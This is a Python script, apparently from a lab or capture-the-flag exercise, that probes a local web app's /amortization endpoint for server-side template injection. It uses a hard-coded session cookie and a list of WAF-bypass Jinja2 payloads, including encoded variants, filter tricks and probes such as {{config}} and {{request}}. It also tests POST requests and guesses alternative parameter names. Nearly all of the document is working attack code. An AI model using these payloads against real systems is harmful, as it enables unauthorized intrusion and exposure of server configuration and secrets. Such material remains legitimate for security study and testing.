import requests
import urllib.parse

TARGET = "http://127.0.0.1:32789/amortization"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}

# WAF bypass payloads for {{7*7}}
payloads = [
    ("url_encoded", "%7B%7B7*7%7D%7D"),
    ("double_url_encoded", "%257B%257B7*7%257D%257D"),
    ("unicode_escape", "{{7*7}}"),  # will be sent raw via packet
    ("newline_injection", "{{\n7*7\n}}"),
    ("tab_injection", "{{\t7\t*\t7\t}}"),
    ("space_padding", "{{ 7 * 7 }}"),
    ("concat_bypass", "{{7}}{{7}}"),
    ("comment_bypass", "{{7{#comment#}*7}}"),
    ("set_variable", "{% set x=7 %}{{x*x}}"),
    ("for_loop", "{% for i in [7] %}{{i*i}}{% endfor %}"),
    ("if_true", "{% if 1 %}{{7*7}}{% endif %}"),
    ("raw_tag", "{% raw %}{{7*7}}{% endraw %}"),
    ("attr_filter", "{{7|attr('__mul__')(7)}}"),
    ("int_filter", "{{'7'|int * 7}}"),
    ("math_expression", "{{49}}"),
    ("hex_value", "{{0x31}}"),
    ("list_index", "{{[7,7,7,7,7,7,7][6]}}"),
    ("dict_access", "{{{'a':49}['a']}}"),
    ("range_sum", "{{range(7)|sum}}"),
    ("lipsum_test", "{{lipsum}}"),
    ("config_test", "{{config}}"),
    ("self_test", "{{self}}"),
    ("namespace_test", "{{namespace}}"),
    ("cycler_test", "{{cycler}}"),
    ("joiner_test", "{{joiner}}"),
    ("request_test", "{{request}}"),
    ("g_test", "{{g}}"),
    ("session_test", "{{session}}"),
]

print("[*] Testing WAF bypass payloads on /amortization?term=...")
print(f"{'Payload Name':<25} {'Status':<8} {'Body Len':<10} {'Contains 49':<12} {'Snippet'}")
print("-" * 100)

for name, payload in payloads:
    try:
        # Use raw request to control exact query string
        url = f"{TARGET}?term={payload}"
        r = requests.get(url, cookies=COOKIE, allow_redirects=False, timeout=5, 
                        headers={"User-Agent": "Mozilla/5.0"})
        
        has_49 = "49" in r.text and "{{" not in r.text
        snippet = ""
        if r.status_code != 400:
            # Extract interesting content
            if has_49:
                snippet = "[!!!] SSTI RENDER DETECTED!"
            elif "N/A" not in r.text[:200]:
                snippet = r.text[:100].replace('\n', ' ').strip()
            else:
                snippet = f"Normal page ({len(r.text)}B)"
        else:
            snippet = r.text[:80].replace('\n', ' ').strip()
            
        print(f"{name:<25} {r.status_code:<8} {len(r.text):<10} {str(has_49):<12} {snippet}")
        
    except Exception as e:
        print(f"{name:<25} ERROR: {e}")

# Also test POST method (maybe WAF only applies to GET)
print("\n[*] Testing POST method on /amortization...")
try:
    r = requests.post(TARGET, data={"term": "{{7*7}}"}, cookies=COOKIE, 
                     allow_redirects=False, timeout=5)
    print(f"  POST status={r.status_code}, len={len(r.text)}, has_49={'49' in r.text and '{{' not in r.text}")
    if r.status_code != 400 and r.status_code != 405:
        print(f"  Snippet: {r.text[:200]}")
except Exception as e:
    print(f"  POST ERROR: {e}")

# Test other parameter names
print("\n[*] Testing alternative parameter names...")
alt_params = ["t", "te", "ter", "terms", "period", "months", "duration", "n", "num", "count"]
for param in alt_params:
    try:
        r = requests.get(TARGET, params={param: "{{7*7}}"}, cookies=COOKIE, 
                        allow_redirects=False, timeout=5)
        if r.status_code != 400:
            has_49 = "49" in r.text and "{{" not in r.text
            print(f"  {param}={{7*7}} -> status={r.status_code}, has_49={has_49}")
            if has_49:
                print(f"    [!!!] RENDER FOUND! Snippet: {r.text[:200]}")
    except:
        pass

print("\n[*] Done.")
